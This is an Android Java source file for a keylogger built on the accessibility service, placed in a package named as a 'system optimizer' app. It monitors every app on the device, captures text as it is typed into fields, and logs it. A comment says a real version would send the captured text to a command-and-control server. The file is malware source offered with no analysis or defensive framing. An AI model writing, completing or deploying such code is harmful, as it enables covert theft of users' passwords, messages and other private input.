package com.example.systemoptimizer.service;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import java.util.ArrayList;
import java.util.List;

public class KeyloggerService extends AccessibilityService {
    private static final String TAG = "KeyloggerService";

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        final int eventType = event.getEventType();
        if (eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            String text = event.getText().toString();
            Log.d(TAG, "Logged: " + text);
            // In a real implementation, you would buffer this text and send it to the C2 server.
        }
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "Service interrupted");
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.packageNames = null; // Monitor all apps
        info.notificationTimeout = 100;
        this.setServiceInfo(info);
        Log.d(TAG, "Keylogger service connected.");
    }
}